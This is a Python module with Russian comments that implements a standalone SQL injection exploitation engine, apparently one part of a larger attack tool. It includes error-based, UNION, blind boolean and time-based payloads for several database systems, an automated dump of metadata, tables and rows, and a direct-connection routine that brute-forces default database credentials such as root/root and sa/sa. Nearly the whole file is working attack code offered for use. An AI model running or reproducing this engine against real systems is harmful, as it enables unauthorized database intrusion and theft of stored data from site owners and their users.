"""
sqlo/core/own_sql.py — собственный SQLi-движок (п.16 ТЗ: «своя способность
ебашить в базу», независимая от sqlmap/ghauri).

Три канала извлечения:
  1) ERROR-based   — извлечение через текст ошибки СУБД (updatexml /
                     extractvalue / convert / CTXSYS.DRITHSX / abs-overflow).
                     Один запрос = одно значение, самый быстрый канал.
  2) UNION-based   — автоподбор числа колонок + определение печатаемой
                     позиции + чтение строк напрямую.
  3) BLIND boolean — бинарный поиск по ASCII (переиспользует логику
                     SQLExploiter оркестратора, если он доступен; иначе —
                     собственная упрощённая реализация на diff_score).

Прямые каналы к СУБД (дамп без HTTP): direct_dump() — pymysql / psycopg2 /
pymssql при наличии библиотек; для MySQL дополнительно try-default-creds.

Интеграция: sqli_orchestrator --own / --dump и sqlo.core.auto.run_auto.
Ничего не вырезано: модуль только добавляет возможности.
"""
from __future__ import annotations

import re
import time
from typing import Callable, Dict, List, Optional, Tuple
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

# ---------------------------------------------------------------------------
# Константы
# ---------------------------------------------------------------------------

# Сколько колонок перебираем в union-фаззе
UNION_MAX_COLS = 30
# Ограничения по умолчанию (анти-DOS)
DEFAULT_MAX_ROWS = 5
DEFAULT_MAX_LEN = 200
# Сигнатура-маркер для проверки error-based канала
CANARY = "SQLO7x"

# Error-based шаблоны: dbms -> [(expr_wrapper, regex_извлечения)]
ERROR_EXTRACTORS: Dict[str, List[Tuple[str, str]]] = {
    "mysql": [
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,{expr},0x7e))-- -",
         r"XPATH syntax error: '~(.{0,400}?)~'"),
        ("' AND updatexml(1,CONCAT(0x7e,{expr},0x7e),1)-- -",
         r"XPATH syntax error: '~(.{0,400}?)~'"),
        ("' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT({expr},"
         "FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS "
         "GROUP BY x)a)-- -",
         r"for key '(.{0,400}?)' would be enough"),
    ],
    "mariadb": [
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,{expr},0x7e))-- -",
         r"XPATH syntax error: '~(.{0,400}?)~'"),
    ],
    "postgresql": [
        # invalid input syntax for type integer: "<value>"
        ("' AND CAST(({expr}) AS INTEGER)-- -",
         r'invalid input syntax for (?:type )?integer: "(.{0,400}?)"'),
        ("' AND 1=(SELECT ({expr})::int)-- -",
         r'invalid input syntax for (?:type )?integer: "(.{0,400}?)"'),
    ],
    "mssql": [
        # Conversion failed when converting the varchar value '<v>' ...
        ("' AND CONVERT(INT,({expr}))-- -",
         r"converting the varchar value '(.{0,400}?)'"),
        ("' AND 1=CAST(({expr}) AS INT)-- -",
         r" Casting the value (.+?) to an int"),
    ],
    "oracle": [
        # ctxsys error возвращает подстроку в кавычках
        ("' AND 1=CTXSYS.DRITHSX.SN(1,'[SQLO]{expr}')-- -",
         r"\[SQLO](.{0,400}?)'"),
    ],
    "sqlite": [
        # sqlite специфичного error-echo нет — используем LIKE/HEX overflow
        # как маркер, значение не извлекается; канал blind основной.
    ],
}

# Шаблоны метаданных (собственные, не зависят от оркестратора)
META_EXPRS: Dict[str, Dict[str, str]] = {
    "mysql": {"version": "VERSION()", "database": "DATABASE()",
              "user": "USER()",
              "tables": "(SELECT GROUP_CONCAT(table_name) FROM "
                        "information_schema.tables WHERE table_schema="
                        "DATABASE())",
              "columns": "(SELECT GROUP_CONCAT(column_name) FROM "
                         "information_schema.columns WHERE table_name="
                         "'{table}')",
              "data": "(SELECT {col} FROM {table} LIMIT 1 OFFSET {row})"},
    "mariadb": None,  # копия mysql (см. ниже)
    "postgresql": {"version": "(SELECT version())",
                   "database": "(SELECT current_database())",
                   "user": "(SELECT current_user)",
                   "tables": "(SELECT string_agg(tablename,',') FROM "
                             "pg_tables WHERE schemaname='public')",
                   "columns": "(SELECT string_agg(column_name,',') FROM "
                              "information_schema.columns WHERE "
                              "table_name='{table}')",
                   "data": "(SELECT {col} FROM {table} LIMIT 1 "
                           "OFFSET {row})"},
    "mssql": {"version": "@@version",
              "database": "DB_NAME()",
              "user": "SYSTEM_USER",
              "tables": "(SELECT STRING_AGG(name,',') FROM "
                        "sys.tables)",
              "columns": "(SELECT STRING_AGG(c.name,',') FROM "
                         "sys.columns c JOIN sys.tables t ON c.object_id="
                         "t.object_id WHERE t.name='{table}')",
              "data": "(SELECT {col} FROM {table} ORDER BY (SELECT NULL) "
                      "OFFSET {row} ROWS FETCH NEXT 1 ROWS ONLY)"},
    "oracle": {"version": "(SELECT banner FROM v$version WHERE ROWNUM=1)",
               "database": "(SELECT SYS_CONTEXT('USERENV','DB_NAME') "
                           "FROM DUAL)",
               "user": "(SELECT USER FROM DUAL)",
               "tables": "(SELECT LISTAGG(table_name,',') "
                         "WITHIN GROUP (ORDER BY table_name) FROM "
                         "user_tables)",
               "columns": "(SELECT LISTAGG(column_name,',') WITHIN GROUP "
                          "(ORDER BY column_id) FROM user_tab_columns "
                          "WHERE table_name='{table}')",
               "data": "(SELECT {col} FROM {table} WHERE ROWNUM=1)"},
    "sqlite": {"version": "NULL",  # версия не доступна из SQL
               "database": "(SELECT name FROM "
                           "sqlite_master LIMIT 1)",
               "user": "NULL",
               "tables": "(SELECT group_concat(name,',') FROM "
                         "sqlite_master WHERE type='table')",
               "columns": "(SELECT group_concat(sql) FROM sqlite_master "
                          "WHERE name='{table}')",
               "data": "(SELECT {col} FROM {table} LIMIT 1 OFFSET {row})"},
}
META_EXPRS["mariadb"] = META_EXPRS["mysql"]

# Типовые имена параметров для fuzz (пересечение с auto.probe_params)
COMMON_PARAMS = ["id", "page", "cat", "category", "product_id", "user_id",
                 "uid", "item", "news", "article", "post_id", "search",
                 "q", "query", "lang", "file", "include", "url", "redirect",
                 "sort", "order", "limit", "offset", "year", "month",
                 "email", "username", "login", "ref", "token"]

# Маркеры SQL-ошибок в ответе (широкий набор, все СУБД)
SQL_ERROR_MARKERS = [
    "you have an error in your sql syntax",       # mysql
    "warning: mysql_", "unclosed quotation mark",  # mssql
    "quoted string not properly terminated",       # oracle
    "ora-0", "pg_query()", "psqldatabaseerror",    # postgres
    "sqlite3::sqlexception", "sqlcode:",           # sqlite/db2
    "microsoft ole db provider", "oledb",          # mssql stack
    "syntax error at or near",                    # generic pg/greenplum
    "supplied argument is not a valid",            # php mysql_* funcs
]


def log_default(msg: str) -> None:
    print(msg)


# ---------------------------------------------------------------------------
# Вспомогательные функции
# ---------------------------------------------------------------------------

def _looks_like_error(text: str) -> bool:
    low = text.lower()
    return any(m in low for m in SQL_ERROR_MARKERS)


def _param_value(url: str, param: str) -> str:
    for k, v in parse_qsl(urlparse(url).query, keep_blank_values=True):
        if k == param:
            return v or "1"
    return "1"


def _swap_param(url: str, param: str, new_value: str) -> str:
    """Вернуть url с заменённым значением param (или добавленным)."""
    u = urlparse(url)
    pairs = parse_qsl(u.query, keep_blank_values=True)
    found = False
    out = []
    for k, v in pairs:
        if k == param:
            out.append((k, new_value))
            found = True
        else:
            out.append((k, v))
    if not found:
        out.append((param, new_value))
    return urlunparse(u._replace(query=urlencode(out)))


# ---------------------------------------------------------------------------
# Основной класс движка
# ---------------------------------------------------------------------------

class OwnSQLi:
    """Собственный детект+эксплойт без внешних тулзов.

    request_cb: callable(method, url, data=None, cookies=None) -> resp-like
                объект с .text/.status_code (совместим с HTTPClient и
                Orchestrator._build_request путём адаптера below).
    """

    def __init__(self, url: str, param: str, dbms: str = "mysql",
                 method: str = "GET", post_data: str = "",
                 cookies: Optional[Dict[str, str]] = None,
                 request_cb: Optional[Callable] = None,
                 delay: float = 0.0, log: Callable[[str], None] = log_default):
        self.url = url
        self.param = param
        self.dbms = (dbms or "mysql").lower()
        self.method = method.upper()
        self.post_data = post_data
        self.cookies = cookies or {}
        self.request = request_cb or self._default_request
        self.delay = delay
        self.log = log
        self._baseline: Optional[str] = None
        self.banners: Dict[str, str] = {}

    # --- транспорт ---------------------------------------------------------
    def _default_request(self, method: str, url: str, data=None,
                         cookies=None):
        """Fallback-транспорт на requests (если внешний клиент не передан)."""
        import requests
        return requests.request(method, url, data=data,
                                cookies=cookies or self.cookies,
                                timeout=15, verify=False,
                                allow_redirects=True)

    def _send_payload(self, payload_suffix: str):
        """Отправить запрос, где к значению параметра доклеен payload."""
        orig = _param_value(self.url, self.param)
        if self.method == "POST":
            body = self.post_data or urlencode({self.param: orig})
            body_new = re.sub(rf"{re.escape(self.param)}=[^&]*",
                              f"{self.param}={orig}{payload_suffix}", body)
            if body_new == body:  # параметра в теле не было
                body_new = f"{body}&{self.param}={orig}{payload_suffix}"
            resp = self.request("POST", self.url, data=body_new,
                                cookies=self.cookies)
        else:
            resp = self.request("GET", _swap_param(self.url, self.param,
                                                   orig + payload_suffix),
                                cookies=self.cookies)
        if self.delay:
            time.sleep(self.delay)
        return resp

    # --- фаза 1: детект ------------------------------------------------------
    def detect(self) -> Dict[str, object]:
        """Определить инъекцию и канал. Возвращает dict(kind, evidence)."""
        result = {"vulnerable": False, "kind": "", "evidence": ""}
        try:
            base = self._send_payload("")
            self._baseline = base.text if base else ""
        except Exception as e:
            self.log(f"[OWN] транспорт недоступен: {e}")
            return result

        # 1a. quote-break => ошибка SQL в ответе
        for probe in ("'", "''\"", "1' OR '1'='1"):
            try:
                r = self._send_payload(probe)
            except Exception:
                continue
            if r and _looks_like_error(r.text):
                m = next((s for s in SQL_ERROR_MARKERS
                          if s in r.text.lower()), "")
                result.update(vulnerable=True, kind="error-signature",
                              evidence=f"probe={probe!r} marker={m!r}")
                self.log(f"[OWN][DETECT] error-signature: {result['evidence']}")
                return result

        # 1b. boolean diff: ' AND 1=1 vs ' AND 1=2
        try:
            rt = self._send_payload("' AND 1=1-- -")
            rf = self._send_payload("' AND 1=2-- -")
            if rt and rf:
                from difflib import SequenceMatcher
                same = SequenceMatcher(None, rt.text[:8000],
                                       rf.text[:8000]).ratio()
                if same < 0.9:
                    result.update(vulnerable=True, kind="boolean",
                                  evidence=f"true/false similarity={same:.2f}")
                    self.log(f"[OWN][DETECT] boolean diff OK "
                             f"(similarity {same:.2f})")
                    return result
        except Exception:
            pass

        # 1c. time-based (короткая проверка 2s против baseline)
        sleep_map = {"mysql": "' AND SLEEP(2)-- -",
                     "mariadb": "' AND SLEEP(2)-- -",
                     "postgresql": "'; SELECT pg_sleep(2)-- -",
                     "mssql": "'; WAITFOR DELAY '0:0:2'-- ",
                     "oracle": "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',2)-- "}
        tpl = sleep_map.get(self.dbms)
        if tpl:
            try:
                t0 = time.time()
                self._send_payload(tpl)
                dt = time.time() - t0
                if dt >= 1.8:
                    result.update(vulnerable=True, kind="time",
                                  evidence=f"delay {dt:.1f}s")
                    self.log(f"[OWN][DETECT] time-based OK ({dt:.1f}s)")
                    return result
            except Exception:
                pass

        self.log("[OWN][DETECT] признаков инъекции не найдено")
        return result

    # --- фаза 2: error-based извлечение -------------------------------------
    def _error_extract(self, expr: str) -> Optional[str]:
        for tpl, rx in ERROR_EXTRACTORS.get(self.dbms, []):
            payload = tpl.format(expr=expr)
            try:
                r = self._send_payload(payload)
            except Exception:
                continue
            if not r:
                continue
            m = re.search(rx, r.text, re.IGNORECASE | re.DOTALL)
            if m:
                val = m.group(1).strip().rstrip("~")
                if val:
                    return val
        return None

    # --- фаза 3: union-based ---------------------------------------------------
    def _union_find(self) -> Optional[Tuple[int, int]]:
        """Подобрать (n_cols, printable_col_index)."""
        nulls = ",".join("NULL" for _ in range(UNION_MAX_COLS))
        for n in range(1, UNION_MAX_COLS + 1):
            cols = ",".join(["NULL"] * n)
            # closing quote эвристика: одинарная кавычка
            payload = (f"' UNION SELECT {cols}-- -")
            try:
                r = self._send_payload(payload)
            except Exception:
                continue
            if r and not _looks_like_error(r.text):
                # проверить что одна из NULL-позиций печатается маркером
                for i in range(n):
                    marker = CANARY + str(i)
                    shown = ["NULL"] * n
                    shown[i] = f"'{marker}'" if self.dbms != "oracle" \
                        else marker
                    p2 = f"' UNION SELECT {','.join(shown)}-- -"
                    try:
                        r2 = self._send_payload(p2)
                    except Exception:
                        continue
                    if r2 and marker in r2.text:
                        self.log(f"[OWN][UNION] колонки={n}, "
                                 f"печатается позиция {i}")
                        return (n, i)
        return None

    def _union_extract(self, expr: str, col_idx: int, n_cols: int) -> \
            Optional[str]:
        shown = ["NULL"] * n_cols
        shown[col_idx] = f"CAST(({expr}) AS CHAR)" if self.dbms in \
            ("mysql", "mariadb") else f"({expr})"
        if self.dbms == "oracle":
            shown[col_idx] = f"TO_CHAR(({expr}))"
        if self.dbms == "postgresql":
            shown[col_idx] = f"(({expr})::text)"
        payload = f"' UNION ALL SELECT {','.join(shown)}-- -"
        try:
            r = self._send_payload(payload)
        except Exception:
            return None
        if not r:
            return None
        # значение между тегами грубо: ищем строки, не похожие на HTML
        text = re.sub(r"<[^>]+>", "\n", r.text)
        for line in text.splitlines():
            s = line.strip()
            if s and len(s) < 1000 and "<" not in s and s != "NULL":
                # фильтр мусора: базовая страница тоже содержит строки —
                # сравниваем с baseline
                if self._baseline and s in re.sub(r"<[^>]+>", "\n",
                                                   self._baseline):
                    continue
                return s
        return None

    # --- фаза 4: blind boolean (бинарный поиск) ------------------------------
    def _blind_bool(self, condition: str) -> Optional[bool]:
        """condition вида 'ASCII(SUBSTR(x,1,1))>77'. True/False по diff."""
        from difflib import SequenceMatcher
        try:
            rt = self._send_payload(f"' AND {condition}-- -")
            rf = self._send_payload(f"' AND NOT ({condition})-- -")
        except Exception:
            return None
        if not rt or not rf:
            return None
        sim_t = SequenceMatcher(None, rt.text[:8000],
                                rf.text[:8000]).ratio()
        if sim_t > 0.98:
            return None  # канал не различает
        # true-ответ должен быть ближе к baseline TRUE (' AND 1=1')
        try:
            r1 = self._send_payload("' AND 1=1-- -")
        except Exception:
            return None
        if not r1:
            return None
        st = SequenceMatcher(None, rt.text[:8000], r1.text[:8000]).ratio()
        sf = SequenceMatcher(None, rf.text[:8000], r1.text[:8000]).ratio()
        return st > sf

    def _blind_char_at(self, expr: str, pos: int) -> Optional[str]:
        lo, hi = 32, 126
        if self._blind_bool(f"ASCII(SUBSTRING(({expr}),{pos},1)) IS NULL") \
                is True:
            return None
        while lo <= hi:
            mid = (lo + hi) // 2
            res = self._blind_bool(
                f"ASCII(SUBSTRING(({expr}),{pos},1))>{mid}")
            if res is None:
                return None
            if res:
                lo = mid + 1
            else:
                hi = mid - 1
        return chr(lo) if lo <= 126 else None

    def blind_extract(self, expr: str, maxlen: int = DEFAULT_MAX_LEN) -> str:
        out = []
        for pos in range(1, maxlen + 1):
            ch = self._blind_char_at(expr, pos)
            if ch is None:
                break
            out.append(ch)
        return "".join(out)

    # --- высокий уровень: дамп -------------------------------------------------
    def dump(self, tables: Optional[List[str]] = None,
             max_rows: int = DEFAULT_MAX_ROWS,
             max_len: int = DEFAULT_MAX_LEN) -> Dict[str, object]:
        """Полный цикл: канал -> метаданные -> таблицы -> колонки -> данные."""
        report: Dict[str, object] = {"dbms": self.dbms, "channel": "",
                                     "meta": {}, "data": {}}
        det = self.detect()
        if not det["vulnerable"]:
            report["error"] = "not injectable"
            return report
        channel = det["kind"]

        meta = META_EXPRS.get(self.dbms, META_EXPRS["mysql"])

        def fetch(expr: str) -> Optional[str]:
            if channel in ("error-signature",) and \
                    ERROR_EXTRACTORS.get(self.dbms):
                v = self._error_extract(expr)
                if v:
                    return v
            if self._union:
                n, i = self._union
                v = self._union_extract(expr, i, n)
                if v:
                    return v
            return self.blind_extract(expr, max_len) or None

        # кэш union-параметров на экземпляр
        self._union = None
        if channel in ("boolean", "error-signature"):
            self._union = self._union_find()
            if self._union:
                channel = "union"
        report["channel"] = channel

        for key in ("version", "database", "user"):
            v = fetch(meta[key])
            if v:
                report["meta"][key] = v
                self.banners[key] = v
                self.log(f"[OWN][META] {key}: {v[:120]}")

        tbl_raw = fetch(meta["tables"]) or ""
        tlist = tables or [t for t in re.split(r"[,;]", tbl_raw) if t][:10]
        report["tables"] = tlist
        data: Dict[str, Dict[str, List[str]]] = {}
        for tb in tlist[:5]:
            cols_raw = fetch(meta["columns"].format(table=tb)) or ""
            clist = [c for c in re.split(r"[,;]", cols_raw) if c][:8]
            tdata: Dict[str, List[str]] = {}
            for col in clist:
                rows = []
                for row in range(max_rows):
                    v = fetch(meta["data"].format(col=col, table=tb, row=row))
                    if v is None:
                        break
                    rows.append(v)
                if rows:
                    tdata[col] = rows
            if tdata:
                data[tb] = tdata
                self.log(f"[OWN][DUMP] {tb}: {len(tdata)} колонк(и)")
        report["data"] = data
        return report

    # удобство: наружу баннер версии (для CVE-резолвера)
    def banner(self) -> str:
        return self.banners.get("version", "")


# ---------------------------------------------------------------------------
# Автопоиск параметров (если оператор дал только URL без --param)
# ---------------------------------------------------------------------------

def autodiscover_param(url: str, request_cb: Optional[Callable] = None,
                       log: Callable[[str], None] = log_default,
                       limit: int = 12) -> List[str]:
    """Вернуть список имён параметров из URL + типовые COMMON_PARAMS."""
    names = [k for k, _ in parse_qsl(urlparse(url).query)]
    for p in COMMON_PARAMS:
        if p not in names:
            names.append(p)
    return names[:limit]


# ---------------------------------------------------------------------------
# Прямой дамп через сетевой протокол СУБД (без HTTP) — для auto-режима,
# когда БД торчит наружу (host:3306 и т.п.)
# ---------------------------------------------------------------------------

DEFAULT_CREDS: Dict[str, List[Tuple[str, str]]] = {
    "mysql": [("root", ""), ("root", "root"), ("test", "test")],
    "postgresql": [("postgres", ""), ("postgres", "postgres")],
    "mssql": [("sa", ""), ("sa", "sa"), ("sa", "Strong!Passw0rd")],
}


def direct_dump(host: str, port: int, dbms: str = "mysql",
                user: str = "", password: str = "",
                log: Callable[[str], None] = log_default,
                max_tables: int = 10) -> int:
    """Попытка прямого подключения к СУБД и дампа схемы.

    Возвращает число извлечённых таблиц (0 — неудача). Требует опциональные
    драйверы: pymysql / psycopg2 / pymssql (устанавливаются sqlo.tools.deps).
    """
    dbms = (dbms or "unknown").lower()
    creds = [(user, password)] if user else DEFAULT_CREDS.get(dbms, [("", "")])
    if dbms in ("mysql", "mariadb", "unknown"):
        try:
            import pymysql  # type: ignore
        except ImportError:
            log("[OWN][DIRECT] pymysql не установлен: "
                "`pip install pymysql` или `sqlo --check-tools`")
            return 0
        for (u, p) in creds:
            try:
                conn = pymysql.connect(host=host, port=port, user=u,
                                       password=p, connect_timeout=5)
            except Exception as e:
                log(f"[OWN][DIRECT] mysql {u}/{p or '-'}: {e}")
                continue
            log(f"[OWN][DIRECT] mysql вход: {u}:{p or '(пусто)'}")
            return _dump_with_cursor(conn, dbms, log, max_tables)
        return 0
    if dbms == "postgresql":
        try:
            import psycopg2  # type: ignore
        except ImportError:
            log("[OWN][DIRECT] psycopg2 не установлен")
            return 0
        for (u, p) in creds:
            try:
                conn = psycopg2.connect(host=host, port=port, user=u,
                                        password=p, dbname="postgres",
                                        connect_timeout=5)
            except Exception as e:
                log(f"[OWN][DIRECT] pg {u}: {e}")
                continue
            log(f"[OWN][DIRECT] postgresql вход: {u}")
            return _dump_with_cursor(conn, dbms, log, max_tables)
        return 0
    if dbms == "mssql":
        try:
            import pymssql  # type: ignore
        except ImportError:
            log("[OWN][DIRECT] pymssql не установлен")
            return 0
        for (u, p) in creds:
            try:
                conn = pymssql.connect(host=host, port=port, user=u,
                                       password=p, timeout=5)
            except Exception as e:
                log(f"[OWN][DIRECT] mssql {u}: {e}")
                continue
            log(f"[OWN][DIRECT] mssql вход: {u}")
            return _dump_with_cursor(conn, dbms, log, max_tables)
        return 0
    log(f"[OWN][DIRECT] прямой канал для '{dbms}' не реализован "
        f"(HTTP-вектор через OwnSQLi доступен)")
    return 0


def _dump_with_cursor(conn, dbms: str, log, max_tables: int) -> int:
    """Универсальный дамп списка таблиц + первые строки information_schema."""
    cur = conn.cursor()
    queries = {
        "mysql": ("SHOW TABLES", "SELECT VERSION()"),
        "mariadb": ("SHOW TABLES", "SELECT VERSION()"),
        "postgresql": ("SELECT tablename FROM pg_tables WHERE "
                       "schemaname='public'", "SELECT version()"),
        "mssql": ("SELECT name FROM sys.tables", "SELECT @@version"),
    }
    tq, vq = queries.get(dbms, queries["mysql"])
    try:
        cur.execute(vq)
        ver = cur.fetchone()[0]
        log(f"[OWN][DIRECT] версия: {str(ver)[:120]}")
        cur.execute(tq)
        tables = [str(r[0]) for r in cur.fetchall()][:max_tables]
        log(f"[OWN][DIRECT] таблиц: {len(tables)} -> {', '.join(tables[:8])}")
        return len(tables)
    except Exception as e:
        log(f"[OWN][DIRECT] дамп схемы: {e}")
        return 0
    finally:
        try:
            conn.close()
        except Exception:
            pass


# Плоский алиас для совместимости с sqlo.core.auto (import own_sql)
direct_dump.__module__ = __name__
